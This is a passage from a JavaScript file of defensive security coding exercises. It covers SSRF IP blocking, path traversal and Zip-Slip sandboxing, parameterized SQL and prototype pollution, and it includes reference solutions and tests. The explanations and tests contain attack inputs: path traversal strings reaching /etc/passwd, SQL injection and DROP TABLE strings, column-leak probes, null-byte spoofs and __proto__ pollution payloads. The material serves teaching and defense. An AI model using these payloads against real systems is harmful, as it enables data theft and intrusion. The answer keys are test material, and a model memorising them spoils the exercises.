  <li>Normalize trimmed lowercase <code>ipAddress</code>.</li>
  <li>Handle IPv6-mapped IPv4:
    <ul>
      <li>Dotted form <code>::ffff:A.B.C.D</code> → extract <code>A.B.C.D</code> and validate as IPv4.</li>
      <li>Hex form <code>::ffff:XXXX:YYYY</code> (e.g. <code>::ffff:7f00:1</code> or <code>::ffff:a9fe:a9fe</code>) → convert two 16-bit hex words into 4 dotted decimal octets!</li>
    </ul>
  </li>
  <li>For IPv4 (4 decimal octets <code>0..255</code> without invalid leading/overflow values): block <code>127.0.0.0/8</code> (loopback), <code>10.0.0.0/8</code>, <code>172.16.0.0/12</code> (172.16..31), <code>192.168.0.0/16</code>, <code>169.254.0.0/16</code> (link-local / IMDS), <code>100.64.0.0/10</code> (CGNAT: 100.64..127), and <code>0.0.0.0/8</code>.</li>
  <li>For native IPv6: block <code>::1</code>, <code>::</code>, link-local <code>fe80..febf</code> (<code>fe80::/10</code>), and ULA <code>fc00..fdff</code> (<code>fc00::/7</code>).</li>
  <li>Return <code>{ allowed: true, reason: 'PUBLIC_IP_ALLOWED' }</code> or <code>{ allowed: false, reason: 'BLOCKED_INTERNAL_IP' | 'INVALID_IP_FORMAT' }</code>.</li>
</ul>`,
      functionName: 'validateOutboundFetchIp',
      starterCode: `/**
 * @param {string} ipAddress
 */
function validateOutboundFetchIp(ipAddress) {
  // Implement SSRF private CIDR + IMDS + IPv6-mapped IPv4 blocker
}`,
      referenceSolution: `function validateOutboundFetchIp(ipAddress) {
  const ip = String(ipAddress ?? '').trim().toLowerCase();
  if (!ip) return { allowed: false, reason: 'INVALID_IP_FORMAT' };

  const checkIpv4Parts = (a, b, c, d) => {
    if ([a, b, c, d].some(n => !Number.isInteger(n) || n < 0 || n > 255)) {
      return { allowed: false, reason: 'INVALID_IP_FORMAT' };
    }
    if (
      a === 0 ||
      a === 10 ||
      a === 127 ||
      (a === 169 && b === 254) ||
      (a === 172 && b >= 16 && b <= 31) ||
      (a === 192 && b === 168) ||
      (a === 100 && b >= 64 && b <= 127)
    ) {
      return { allowed: false, reason: 'BLOCKED_INTERNAL_IP' };
    }
    return { allowed: true, reason: 'PUBLIC_IP_ALLOWED' };
  };

  if (ip.startsWith('::ffff:')) {
    const tail = ip.slice(7);
    if (/^\\d+\\.\\d+\\.\\d+\\.\\d+$/.test(tail)) {
      const nums = tail.split('.').map(Number);
      return checkIpv4Parts(nums[0], nums[1], nums[2], nums[3]);
    }
    const hexPair = tail.match(/^([0-9a-f]{1,4}):([0-9a-f]{1,4})$/);
    if (hexPair) {
      const hi = parseInt(hexPair[1], 16), lo = parseInt(hexPair[2], 16);
      return checkIpv4Parts((hi >> 8) & 0xff, hi & 0xff, (lo >> 8) & 0xff, lo & 0xff);
    }
    return { allowed: false, reason: 'INVALID_IP_FORMAT' };
  }

  if (/^\\d+\\.\\d+\\.\\d+\\.\\d+$/.test(ip)) {
    const nums = ip.split('.').map(Number);
    return checkIpv4Parts(nums[0], nums[1], nums[2], nums[3]);
  }

  if (ip.includes(':')) {
    if (ip === '::1' || ip === '::' || ip === '0:0:0:0:0:0:0:1') {
      return { allowed: false, reason: 'BLOCKED_INTERNAL_IP' };
    }
    const firstWordMatch = ip.match(/^([0-9a-f]{1,4}):/);
    if (!firstWordMatch) return { allowed: false, reason: 'INVALID_IP_FORMAT' };
    const w0 = parseInt(firstWordMatch[1], 16);
    if ((w0 & 0xfe00) === 0xfc00 || (w0 & 0xffc0) === 0xfe80) {
      return { allowed: false, reason: 'BLOCKED_INTERNAL_IP' };
    }
    return { allowed: true, reason: 'PUBLIC_IP_ALLOWED' };
  }

  return { allowed: false, reason: 'INVALID_IP_FORMAT' };
}`,
      hints: [
        'Parse hex IPv4-mapped IPv6 forms like <code>::ffff:a9fe:a9fe</code> (<code>169.254.169.254</code>) into numeric octets so attackers cannot disguise IMDS in hex!',
        'Verify CGNAT <code>100.64.0.0/10</code>, RFC 1918, loopback, and IPv6 ULA/link-local bitmasks.'
      ],
      tests: [
        {
          description: 'Blocks AWS/GCP cloud metadata endpoint disguise in hex IPv6-mapped IPv4 (::ffff:a9fe:a9fe)',
          input: ['::ffff:a9fe:a9fe'],
          expected: { allowed: false, reason: 'BLOCKED_INTERNAL_IP' }
        },
        {
          description: 'Blocks RFC 1918 private VPC CIDR 172.24.10.5',
          input: ['172.24.10.5'],
          expected: { allowed: false, reason: 'BLOCKED_INTERNAL_IP' }
        },
        {
          description: 'Permits legitimate public CDN / webhook egress IP',
          input: ['104.18.26.120'],
          expected: { allowed: true, reason: 'PUBLIC_IP_ALLOWED' }
        }
      ]
    },
    {
      id: 'sec-39',
      title: 'Path Traversal & Zip-Slip Sandbox Resolver',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Intermediate',
      xp: 125,
      conceptExplanation: `<h4>Defeating <code>../</code>, Double URL-Encoding, Null Bytes &amp; Prefix-Sibling Traps</h4>
<p>File download and archive extraction handlers often fall victim to <strong>Path Traversal</strong> (<code>../../etc/passwd</code>) or <strong>Zip-Slip</strong>. Classic implementation traps include:</p>
<ul>
  <li><strong>Double Decoding:</strong> Filtering <code>../</code> once before URL-decoding lets <code>%252e%252e%252f</code> slip past!</li>
  <li><strong>Missing Trailing-Separator Check:</strong> Checking <code>resolved.startsWith('/srv/uploads')</code> WITHOUT appending <code>'/'</code> allows <code>/srv/uploads-secret/key.pem</code>!</li>
  <li><strong>Mixed Separators &amp; Null Bytes:</strong> Passing Windows backslashes <code>..\\..\\</code> or <code>file.pdf\\0.jpg</code>.</li>
</ul>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Sandboxing Java Action File Paths Under Constants.TempDir',
        explanation: 'In custom Java actions unpacking ZIP attachments or serving static files, canonicalize the target Path and verify target.startsWith(root.toAbsolutePath().normalize()) before opening streams.'
      },
      interviewQuestion: {
        targetFirms: 'Cloudflare, Dropbox, GitHub, Datadog',
        question: 'Why does path.resolve(root, userInput).startsWith(root) still contain a directory escape vulnerability?',
        whatInterviewerExpects: 'If root is "/var/uploads" (no trailing slash) and the resolved path is "/var/uploads-private/secret.txt", startsWith("/var/uploads") erroneously returns true! Must check startsWith(normalizedRoot + "/"). Also reject null bytes and resolve relative segments cleanly.',
        trapToAvoid: 'Running replace("../", "") (defeated by "....//" becoming "../"!).',
        modelAnswer: '<p>Stripping <code>../</code> once is bypassed by nested <code>....//</code> or double-encoded <code>%252e%252e/</code>. Meanwhile, <code>resolved.startsWith("/srv/data")</code> lets sibling folders like <code>/srv/data-backups/dump.sql</code> pass! Always decode iteratively, reject null bytes, normalize segments via stack resolution, and check <code>resolved.startsWith(rootWithTrailingSlash)</code>.</p>'
      },
      beginnerGuide: [
        "<h4>Why Path Traversal &amp; Zip-Slip Defense Exists</h4>",
        "<p>Suppose your API serves user reports via <code>GET /files?name=report.pdf</code> and loads <code>/srv/uploads/</code> + <code>name</code>. An attacker sends <code>?name=../../../../etc/passwd</code> or <code>?name=../../.env</code> and walks straight out of your upload directory to read database passwords and TLS private keys! The exact same bug inside ZIP archive extractors is called <strong>Zip-Slip</strong>.</p>",
        "<h4>Tricky Bypasses That Fool Naive Code</h4>",
        "<ul>",
        "  <li><strong>Single-pass <code>replace(\"../\", \"\")</code>:</strong> Sending <code>....//</code> collapses into <code>../</code> right after one replace!</li>",
        "  <li><strong>Double URL-encoding &amp; Null Bytes:</strong> Sending <code>%252e%252e%252f</code> bypasses filters checking before decoding, and <code>report.pdf%00.png</code> truncates filenames in C-backed routines.</li>",
        "  <li><strong>Prefix-Sibling Trap:</strong> Checking <code>resolved.startsWith(\"/srv/uploads\")</code> WITHOUT a trailing slash returns <code>true</code> for <code>/srv/uploads-secret/keys.txt</code>!</li>",
        "</ul>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Reject null bytes &amp; decode iteratively (bounded):</strong> Decode URL-encoded segments up to a safe bound and reject <code>\\0</code> immediately.</li>",
        "  <li><strong>Normalize slashes &amp; resolve path stack cleanly:</strong> Convert <code>\\</code> to <code>/</code>, walk segments resolving <code>.</code> and <code>..</code>, and track if <code>..</code> ever tries to climb above the sandbox root!</li>",
        "  <li><strong>Verify boundary with trailing slash:</strong> Require <code>resolved.startsWith(normalizedRoot + \"/\")</code> (never bare <code>startsWith(root)</code>).</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Java Actions unpacking ZIP attachments or writing temp files must resolve paths via <code>java.nio.file.Path</code>: call <code>Path safe = root.resolve(entryName).normalize();</code> and assert <code>safe.startsWith(root.normalize())</code> (which in <code>java.nio.file.Path</code> compares path segments safely rather than raw strings!).",
        inFullStack: "Node.js file handlers use <code>path.resolve(root, input)</code>, verify <code>resolved.startsWith(path.resolve(root) + path.sep)</code>, and check <code>fs.realpathSync</code> against symlink escapes before opening file descriptors.",
        mentalBridge: "Never sanitize path strings with regex find-and-replace; resolve the canonical path inside a segment-aware jail and confirm it stays strictly inside <code>root + \"/\"</code>."
      },
      realtimeExample: {
        title: "NexusTrade ZIP Compliance Bundle Safe Extractor",
        scenario: "When institutional clients upload zipped regulatory filings to NexusTrade, the extractor canonicalizes every archive entry path against the temp sandbox and checks <code>realpath</code> against symlink escapes.",
        code: [
          "import path from 'node:path';",
          "import fs from 'node:fs/promises';",
          "",
          "export async function safeArchiveWriteTarget(sandboxRoot, entryName) {",
          "  if (entryName.includes('\\0')) throw new Error('NULL_BYTE_IN_ENTRY');",
          "  const canonRoot = await fs.realpath(sandboxRoot);",
          "  const target = path.resolve(canonRoot, entryName.replace(/\\\\/g, '/'));",
          "  if (!target.startsWith(canonRoot + path.sep)) {",
          "    throw new Error(`ZIP_SLIP_BLOCKED:${entryName}`);",
          "  }",
          "  return target;",
          "}"
        ].join('\n'),
        walkthrough: "Notice <code>canonRoot + path.sep</code> blocks sibling directory escapes like <code>/tmp/sandbox-admin</code>, while resolving <code>fs.realpath(sandboxRoot)</code> handles OS symlinks cleanly before checking entry targets."
      },
      interviewQuestions: [
        {
          targetFirms: "Cloudflare, Dropbox, GitHub, Datadog",
          question: "Why does path.resolve(root, userInput).startsWith(root) still contain a directory escape vulnerability?",
          whatInterviewerExpects: "If root is \"/var/uploads\" (no trailing slash) and the resolved path is \"/var/uploads-private/secret.txt\", startsWith(\"/var/uploads\") erroneously returns true! Must check startsWith(normalizedRoot + \"/\"). Also reject null bytes and resolve relative segments cleanly.",
          trapToAvoid: "Running replace(\"../\", \"\") (defeated by \"....//\" becoming \"../\"!).",
          modelAnswer: "<p>Stripping <code>../</code> once is bypassed by nested <code>....//</code> or double-encoded <code>%252e%252e/</code>. Meanwhile, <code>resolved.startsWith(\"/srv/data\")</code> lets sibling folders like <code>/srv/data-backups/dump.sql</code> pass! Always decode iteratively, reject null bytes, normalize segments via stack resolution, and check <code>resolved.startsWith(rootWithTrailingSlash)</code>.</p>"
        },
        {
          targetFirms: "Cloudflare, Dropbox, GitHub",
          question: "Even if <code>path.resolve(root, entry)</code> stays inside <code>root/</code>, how can a malicious TAR/ZIP file containing a symlink entry still escape your sandbox?",
          whatInterviewerExpects: "Entry 1 extracts a symlink <code>root/sub -&gt; /etc</code>; Entry 2 extracts <code>root/sub/passwd</code>—its lexical path is inside <code>root/</code> yet the OS follows the symlink into <code>/etc/passwd</code>! Reject symlinks in archives and verify <code>fs.realpath</code> of parent directories.",
          trapToAvoid: "Checking only lexical <code>path.resolve</code> without rejecting symlinks during archive extraction.",
          modelAnswer: "<p>A two-step archive attack first writes a symlink <code>uploads/link -&gt; /etc</code> and then writes a regular file to <code>uploads/link/cron.d/evil</code>. Lexically that stays under <code>uploads/</code>, yet the kernel follows the symlink outside! Always reject symlink/hardlink archive entries and verify parent directories via <code>realpath</code>.</p>"
        },
        {
          targetFirms: "Datadog, Stripe",
          question: "Why is storing user uploads on the local container disk and serving them by filename inferior to opaque UUID keys in S3/Object Storage?",
          whatInterviewerExpects: "Assigning a random UUID object key in S3 (storing the user's display filename purely as a metadata column in PostgreSQL) completely eliminates path traversal on the filesystem layer.",
          trapToAvoid: "Using raw user-supplied filenames directly as S3 keys or disk paths.",
          modelAnswer: "<p>The cleanest path-traversal defense is decoupling storage keys from user filenames: store the file in S3 under a server-generated <code>UUIDv4</code> key, save the user's original filename safely in PostgreSQL metadata, and emit it only in an encoded <code>Content-Disposition</code> header.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>resolveSafeSandboxPath(rootDir, userPath)</code> using pure POSIX path normalization.</p>
<ul>
  <li>Decode percent-encoding cleanly in up to 3 iterations (catching malformed escapes → <code>'INVALID_ENCODING'</code>). Reject null bytes (<code>\\0</code>) or empty paths → <code>'NULL_OR_EMPTY_PATH'</code>.</li>
  <li>Normalize backslashes <code>\\\\</code> to <code>/</code>; build stack segments relative to normalized <code>rootDir</code> (dropping <code>.</code> and empty segments; popping on <code>..</code> from relative stack—if <code>..</code> tries to pop above root OR final path equals root with no filename, track escape!). Specifically, start from <code>rootSegments</code> and apply relative segments: if at any point depth &lt; <code>rootSegments.length</code> (escaping sandbox!), reject immediately with <code>'PATH_TRAVERSAL_BLOCKED'</code>!</li>
  <li>Verify final resolved string starts with <code>normalizedRoot + '/'</code>; return <code>{ safe: true, resolvedPath }</code> else <code>{ safe: false, resolvedPath: null, error }</code>.</li>
</ul>`,
      functionName: 'resolveSafeSandboxPath',
      starterCode: `/**
 * @param {string} rootDir
 * @param {string} userPath
 */
function resolveSafeSandboxPath(rootDir, userPath) {
  // Implement Zip-Slip & Path-Traversal sandbox resolver
}`,
      referenceSolution: `function resolveSafeSandboxPath(rootDir, userPath) {
  let decoded = String(userPath ?? '');
  try {
    for (let i = 0; i < 3; i++) {
      const next = decodeURIComponent(decoded);
      if (next === decoded) break;
      decoded = next;
    }
  } catch {
    return { safe: false, resolvedPath: null, error: 'INVALID_ENCODING' };
  }
  if (!decoded || decoded.includes('\\0')) {
    return { safe: false, resolvedPath: null, error: 'NULL_OR_EMPTY_PATH' };
  }

  const normRoot = '/' + String(rootDir || '').replace(/\\\\/g, '/').split('/').filter(Boolean).join('/');
  const rootSegs = normRoot.split('/').filter(Boolean);
  const stack = rootSegs.slice();

  const relSegs = decoded.replace(/\\\\/g, '/').split('/').filter(Boolean);
  for (const seg of relSegs) {
    if (seg === '.') continue;
    if (seg === '..') {
      if (stack.length <= rootSegs.length) {
        return { safe: false, resolvedPath: null, error: 'PATH_TRAVERSAL_BLOCKED' };
      }
      stack.pop();
    } else {
      stack.push(seg);
    }
  }

  const resolvedPath = '/' + stack.join('/');
  if (!resolvedPath.startsWith(normRoot + '/')) {
    return { safe: false, resolvedPath: null, error: 'PATH_TRAVERSAL_BLOCKED' };
  }
  return { safe: true, resolvedPath, error: null };
}`,
      hints: [
        'Loop <code>decodeURIComponent</code> to uncover double-encoded traversal attempts like <code>%252e%252e%252f</code>.',
        'Check stack underflow against <code>rootSegs.length</code> AND assert <code>resolvedPath.startsWith(normRoot + "/")</code> to prevent sibling-folder prefix bypasses.'
      ],
      tests: [
        {
          description: 'Resolves benign nested tenant report inside sandbox root',
          input: ['/srv/nexustrade/uploads', 'tenant-1/2026/./statement.pdf'],
          expected: { safe: true, resolvedPath: '/srv/nexustrade/uploads/tenant-1/2026/statement.pdf', error: null }
        },
        {
          description: 'Blocks double-URL-encoded backslash directory traversal escaping root',
          input: ['/srv/nexustrade/uploads', '%252e%252e%5c%252e%252e%5cetc%5cpasswd'],
          expected: { safe: false, resolvedPath: null, error: 'PATH_TRAVERSAL_BLOCKED' }
        },
        {
          description: 'Rejects null-byte extension spoofing payload',
          input: ['/srv/nexustrade/uploads', 'avatar.png\u0000.exe'],
          expected: { safe: false, resolvedPath: null, error: 'NULL_OR_EMPTY_PATH' }
        }
      ]
    },
    {
      id: 'sec-40',
      title: 'Parameterized SQL Query Builder & Identifier Allowlist',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Intermediate',
      xp: 125,
      conceptExplanation: `<h4>Stopping SQL Injection Across BOTH Values and Structural Identifiers</h4>
<p>Prepared statements (<code>WHERE tenant_id = $1 AND status = $2</code>) bind values as typed wire parameters—never executable SQL syntax. However, prepared parameters <strong>cannot bind table names, column names, or <code>ORDER BY</code> directions</strong>! Dynamically interpolating <code>req.query.sortBy</code> without an explicit allowlist re-opens SQL injection even inside parameterized ORMs!</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Parameterized OQL Queries + Allowlisted Dynamic Sort Columns',
        explanation: 'Never concatenate user sort parameters into Mendix Database ExecuteQuery SQL/OQL strings; bind values with named parameters and validate table/column names against strict metadata allowlists.'
      },
      interviewQuestion: {
        targetFirms: 'Postgres / Supabase, Stripe, Airbnb, Uber',
        question: 'Why do SQL prepared statements fail to cover ORDER BY columns and table names, and how do you make dynamic query builders 100% SQLi-proof?',
        whatInterviewerExpects: 'Placeholders ($1) bind literal scalar values inside AST leaf nodes, not SQL identifiers or keywords. Dynamic column selection/sorting MUST map user tokens through an explicit static allowlist dictionary (Map) into trusted SQL identifiers, failing closed on any unknown key.',
        trapToAvoid: 'Trying to wrap user column names inside quote_ident() without checking an authorization allowlist (leaks hidden/sensitive columns like password_hash!).',
        modelAnswer: '<p>SQL bind parameters (<code>$1</code>) apply solely to scalar expressions, never table or column identifiers. To keep dynamic filtering and sorting SQLi-proof, map caller-supplied table/column strings strictly through an explicit allowlist (failing closed with an error if absent) while pushing every filter value into ordered positional placeholders <code>$1, $2, ...</code>.</p>'
      },
      beginnerGuide: [
        "<h4>Why Parameterized SQL + Identifier Allowlists Exist</h4>",
        "<p>Concatenating user input into SQL (<code>\"SELECT * FROM orders WHERE status = '\" + status + \"'\"</code>) lets attackers inject <code>' OR 1=1 --</code> or <code>'; DROP TABLE orders; --</code> and dump or destroy your entire database! <strong>Prepared Statements (Parameterized Queries)</strong> solve this for values like strings and numbers by sending the SQL template and the values separately over the wire.</p>",
        "<h4>The Hidden SQL Injection Trap: Dynamic Sorting &amp; Columns</h4>",
        "<p>Here is what catches even experienced developers off guard: SQL placeholders (<code>$1</code>, <code>?</code>) ONLY work for <em>values</em>! You cannot write <code>ORDER BY $1</code> to sort by a column name—PostgreSQL treats <code>$1</code> as a constant literal string instead of a column! If you therefore write <code>\"ORDER BY \" + req.query.sortBy</code> directly, you just re-opened SQL injection!</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Allowlist tables &amp; columns explicitly:</strong> Map caller-supplied table names, SELECT columns, and ORDER BY fields strictly through a static policy allowlist—fail closed on any unknown identifier.</li>",
        "  <li><strong>Allowlist sort direction:</strong> Permit only <code>ASC</code> or <code>DESC</code>.</li>",
        "  <li><strong>Bind every filter value as a numbered placeholder:</strong> Push filter values into a <code>params</code> array and emit <code>$1, $2, ...</code> inside the SQL template—never interpolate values into SQL text!</li>",
        "</ol>"
      ].join('\n'),
      mendixComparison: {
        inMendix: "Mendix Domain Model XPath and DataGrid queries parameterize safely by default, yet SQL Injection returns immediately whenever developers call <code>DatabaseConnector.ExecuteQuery</code> with concatenated strings (like dynamic <code>ORDER BY</code> clauses). Always use prepared parameters for values and strict Microflow switch/allowlists for column/sort identifiers.",
        inFullStack: "Full-stack Node.js services use parameterized <code>pg</code> queries (<code>$1, $2</code>) or Drizzle/Prisma typed builders for values, combined with explicit dictionary allowlists mapping API sort keys (e.g., <code>\"createdAt\" -&gt; \"created_at\"</code>) to verified SQL columns.",
        mentalBridge: "Prepared statements protect SQL values; strict static allowlists protect SQL structure (tables, columns, sort directions). You need BOTH whenever users can filter or sort."
      },
      realtimeExample: {
        title: "NexusTrade Dynamic Order-Blotter Safe SQL Builder",
        scenario: "Traders can filter and sort the NexusTrade order blotter by symbol, status, or timestamp; the API maps caller column names through a static allowlist and binds every filter value with PostgreSQL <code>$1..$N</code> placeholders.",
        code: [
          "const ORDER_SORT_MAP = {",
          "  createdAt: 'created_at',",
          "  price: 'limit_price',",
          "  qty: 'quantity'",
          "};",
          "",
          "export function queryOrderBlotter(db, tenantId, filterStatus, sortKey, sortDir) {",
          "  const safeCol = ORDER_SORT_MAP[sortKey];",
          "  if (!safeCol) throw new Error('INVALID_SORT_COLUMN');",
          "  const safeDir = sortDir === 'ASC' ? 'ASC' : 'DESC';",
          "",
          "  const params = [tenantId];",
          "  let sql = 'SELECT id, symbol, limit_price, quantity, status FROM orders WHERE tenant_id = $1';",
          "  if (filterStatus) {",
          "    params.push(filterStatus);",
          "    sql += ` AND status = $${params.length}`;",
          "  }",
          "  sql += ` ORDER BY ${safeCol} ${safeDir} LIMIT 50`;",
          "  return db.any(sql, params);",
          "}"
        ].join('\n'),
        walkthrough: "Notice <code>ORDER_SORT_MAP</code> acts as both a SQLi wall AND a privacy wall—even if a table has an internal <code>risk_notes</code> column, callers can only sort by explicitly mapped public fields, while <code>tenantId</code> and <code>filterStatus</code> travel solely inside <code>params</code>."
      },
      interviewQuestions: [
        {
          targetFirms: "Postgres / Supabase, Stripe, Airbnb, Uber",
          question: "Why do SQL prepared statements fail to cover ORDER BY columns and table names, and how do you make dynamic query builders 100% SQLi-proof?",
          whatInterviewerExpects: "Placeholders ($1) bind literal scalar values inside AST leaf nodes, not SQL identifiers or keywords. Dynamic column selection/sorting MUST map user tokens through an explicit static allowlist dictionary (Map) into trusted SQL identifiers, failing closed on any unknown key.",
          trapToAvoid: "Trying to wrap user column names inside quote_ident() without checking an authorization allowlist (leaks hidden/sensitive columns like password_hash!).",
          modelAnswer: "<p>SQL bind parameters (<code>$1</code>) apply solely to scalar expressions, never table or column identifiers. To keep dynamic filtering and sorting SQLi-proof, map caller-supplied table/column strings strictly through an explicit allowlist (failing closed with an error if absent) while pushing every filter value into ordered positional placeholders <code>$1, $2, ...</code>.</p>"
        },
        {
          targetFirms: "Postgres / Supabase, Stripe, Airbnb",
          question: "Why is wrapping an arbitrary user-supplied column name in PostgreSQL <code>quote_ident()</code> still unsafe without an allowlist?",
          whatInterviewerExpects: "<code>quote_ident()</code> stops syntax breakout, yet still lets an attacker select or sort by sensitive internal columns (e.g., <code>?select=password_hash</code> or timing-oracle sorting on hidden columns!). Only an explicit allowlist stops both SQLi and unauthorized column exposure.",
          trapToAvoid: "Saying escaping identifiers with double-quotes makes arbitrary user-supplied column names safe.",
          modelAnswer: "<p>Escaping an identifier with double quotes prevents syntax injection, yet allows callers to project or binary-search hidden columns via <code>ORDER BY</code> (like sorting users by <code>mfa_secret</code> or <code>fraud_score</code>). Always translate caller keys through a static server-owned allowlist dictionary.</p>"
        },
        {
          targetFirms: "Uber, Shopify",
          question: "How do you safely parameterize a PostgreSQL <code>WHERE id IN (...)</code> list without string-joining array elements?",
          whatInterviewerExpects: "Pass the entire array as a single parameter using <code>WHERE id = ANY($1::text[])</code> (in <code>node-postgres</code>) rather than concatenating values or exploding query plans with variable placeholder counts.",
          trapToAvoid: "Doing <code>WHERE id IN ('${ids.join(\"','\")}')</code> (classic SQL injection!).",
          modelAnswer: "<p>In PostgreSQL + <code>node-postgres</code>, pass the array as a single bound parameter: <code>WHERE id = ANY($1::uuid[])</code>. It stays 100% parameterized, works cleanly even for empty arrays, and keeps prepared statement query plans cached.</p>"
        }
      ],
      problemStatement: `<p>Implement <code>buildSafeSqlQuery(tableName, selectCols, filters, policy)</code>.</p>
<ul>
  <li><code>policy</code>: <code>{ allowedTables: string[], allowedCols: string[] }</code></li>
  <li>Validate <code>tableName</code> is in <code>policy.allowedTables</code> and every key in <code>selectCols</code> and <code>filters</code> is in <code>policy.allowedCols</code> (else return <code>{ ok: false, error: 'UNSAFE_SQL_IDENTIFIER', sql: null, params: [] }</code>).</li>
  <li>Require non-empty <code>selectCols</code>. Sort <code>filters</code> keys alphabetically for deterministic output.</li>
  <li>Build SQL: <code>SELECT col1, col2 FROM tableName</code> + (if filters non-empty: <code> WHERE k1 = $1 AND k2 = $2</code>), returning <code>{ ok: true, error: null, sql, params }</code>.</li>
</ul>`,
      functionName: 'buildSafeSqlQuery',
      starterCode: `/**
 * @param {string} tableName
 * @param {string[]} selectCols
 * @param {Object} filters
 * @param {{ allowedTables: string[], allowedCols: string[] }} policy
 */
function buildSafeSqlQuery(tableName, selectCols, filters, policy) {
  // Implement SQLi-safe allowlisted identifier + $N parameterized builder
}`,
      referenceSolution: `function buildSafeSqlQuery(tableName, selectCols, filters, policy) {
  const tables = new Set((policy && policy.allowedTables) || []);
  const cols = new Set((policy && policy.allowedCols) || []);
  const identRx = /^[a-zA-Z_][a-zA-Z0-9_]*$/;

  if (!tables.has(tableName) || !identRx.test(tableName)) {
    return { ok: false, error: 'UNSAFE_SQL_IDENTIFIER', sql: null, params: [] };
  }
  if (!Array.isArray(selectCols) || selectCols.length === 0) {
    return { ok: false, error: 'UNSAFE_SQL_IDENTIFIER', sql: null, params: [] };
  }
  for (const c of selectCols) {
    if (!cols.has(c) || !identRx.test(c)) {
      return { ok: false, error: 'UNSAFE_SQL_IDENTIFIER', sql: null, params: [] };
    }
  }

  const filterKeys = Object.keys(filters || {}).sort();
  const clauses = [];
  const params = [];
  for (let i = 0; i < filterKeys.length; i++) {
    const k = filterKeys[i];
    if (!cols.has(k) || !identRx.test(k)) {
      return { ok: false, error: 'UNSAFE_SQL_IDENTIFIER', sql: null, params: [] };
    }
    params.push(filters[k]);
    clauses.push(k + ' = $' + (i + 1));
  }

  let sql = 'SELECT ' + selectCols.join(', ') + ' FROM ' + tableName;
  if (clauses.length > 0) sql += ' WHERE ' + clauses.join(' AND ');
  return { ok: true, error: null, sql, params };
}`,
      hints: [
        'Validate BOTH table name and column keys against static allowlists so SQLi payloads or secret column probes fail closed.',
        'Bind untrusted filter values solely as positional parameters <code>$1, $2</code> (even if a value contains <code>\' OR 1=1--</code>, it stays safely inside <code>params</code>!).'
      ],
      tests: [
        {
          description: 'Builds parameterized SQL isolating tautology SQLi string safely into params array',
          input: [
            'orders',
            ['id', 'symbol', 'status'],
            { status: "' OR '1'='1", tenant_id: 't-1' },
            { allowedTables: ['orders'], allowedCols: ['id', 'symbol', 'status', 'tenant_id'] }
          ],
          expected: {
            ok: true,
            error: null,
            sql: 'SELECT id, symbol, status FROM orders WHERE status = $1 AND tenant_id = $2',
            params: ["' OR '1'='1", 't-1']
          }
        },
        {
          description: 'Blocks injected malicious column name attempting UNION or subquery leak',
          input: [
            'orders',
            ['id', 'password_hash FROM users--'],
            { tenant_id: 't-1' },
            { allowedTables: ['orders'], allowedCols: ['id', 'symbol', 'status', 'tenant_id'] }
          ],
          expected: { ok: false, error: 'UNSAFE_SQL_IDENTIFIER', sql: null, params: [] }
        },
        {
          description: 'Blocks unregistered table access cleanly',
          input: [
            'pg_shadow',
            ['id'],
            {},
            { allowedTables: ['orders'], allowedCols: ['id'] }
          ],
          expected: { ok: false, error: 'UNSAFE_SQL_IDENTIFIER', sql: null, params: [] }
        }
      ]
    },
    {
      id: 'sec-41',
      title: 'Prototype Pollution-Safe Deep Merge (`__proto__` Guard)',
      tier: 'Tier 5: OWASP Web & API Defense Engineering',
      difficulty: 'Intermediate',
      xp: 150,
      conceptExplanation: `<h4>How Unchecked Recursive Merges Corrupt Global Node.js Behavior</h4>
<p>In JavaScript, parsing JSON containing <code>{"__proto__": {"isAdmin": true}}</code> or <code>{"constructor": {"prototype": {"shell": "/bin/sh"}}}</code> and feeding it into naive recursive object utilities (historically hitting Lodash, jQuery, Hoek) mutates <code>Object.prototype</code> globally! Every object across the entire Node.js process suddenly inherits <code>user.isAdmin === true</code> or triggers RCE gadgets in template engines!</p>`,
      mendixRosetta: {
        title: 'Mendix Equivalent: Strongly-Typed JSON Parsing vs Dynamic Untyped Object Merging',
        explanation: 'Never merge raw parsed JSON dictionaries straight into application config/state objects in Node BFFs or Pluggable Widget JS utilities without filtering __proto__, constructor, and prototype keys.'
      },
      interviewQuestion: {
        targetFirms: 'Snyk, Shopify, Vercel, GitHub',
        question: 'Explain a Node.js Prototype Pollution attack path end-to-end and how a recursive merge prevents it cleanly.',
        whatInterviewerExpects: 'JSON.parse preserves literal "__proto__" as an own key; recursive merge assigning target["__proto__"][k] walks up to Object.prototype and injects global properties (auth bypass/RCE gadgets). Defense: skip "__proto__", "constructor", "prototype", check own properties, and copy immutably.',
        trapToAvoid: 'Checking key in target instead of Object.prototype.hasOwnProperty.call(target, key).',
        modelAnswer: '<p><code>JSON.parse</code> creates a literal own <code>"__proto__"</code> property. A naive deep merge traverses <code>target["__proto__"]</code>—pointing straight to <code>Object.prototype</code>—and injects properties visible across all objects in the V8 isolate. Safe deep merge skips <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code> at every recursion level and guards lookups with <code>Object.hasOwn</code>.</p>'
      },
      beginnerGuide: [
        "<h4>Why Prototype Pollution Defense Exists</h4>",
        "<p>In JavaScript, nearly every object inherits properties from a shared global blueprint called <code>Object.prototype</code>. If an attacker sends JSON containing <code>{\"__proto__\": {\"isAdmin\": true}}</code> and your Node.js server runs a naive recursive merge (<code>target[key] = merge(target[key], source[key])</code>), writing to <code>target[\"__proto__\"]</code> actually modifies <code>Object.prototype</code> for the <strong>entire Node.js process</strong>!</p>",
        "<h4>Real-World Exploits &amp; RCE Chains</h4>",
        "<p>Once <code>Object.prototype.isAdmin = true</code> (or <code>Object.prototype.shell = \"/bin/sh\"</code>) is polluted, ANY object in memory without an explicit <code>isAdmin</code> property suddenly evaluates <code>if (user.isAdmin)</code> as <code>true</code>—bypassing authentication or triggering Remote Code Execution inside template engines (EJS/Handlebars/Pug) and <code>child_process</code> spawns!</p>",
        "<h4>Step-by-Step Mental Model</h4>",
        "<ol>",
        "  <li><strong>Block dangerous keys at every depth:</strong> Explicitly skip <code>__proto__</code>, <code>constructor</code>, and <code>prototype</code> during object traversal.</li>",
